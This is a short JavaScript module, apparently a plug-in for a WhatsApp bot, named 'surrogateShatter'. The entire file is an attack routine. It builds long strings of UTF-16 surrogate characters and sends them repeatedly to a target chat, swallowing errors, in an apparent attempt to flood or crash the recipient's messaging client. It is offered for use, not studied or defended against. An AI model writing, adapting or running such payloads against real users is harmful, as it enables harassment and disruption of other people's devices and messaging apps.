// surrogateShatter - mismatched UTF-16 surrogate halves, mispaired
module.exports = async function surrogateShatter(sock, jid, n = 15) {
  let sent = 0;
  for (let i = 0; i < n; i++) {
    let s = ''; for (let k = 0; k < 4000; k++) s += (k % 3 === 0) ? '\uD83D' : (k % 3 === 1 ? '\uDE00' : '\uD83D\uDE00');
    try { await sock.sendMessage(jid, { text: s }); sent++; } catch {}
  }
  return { sent };
};
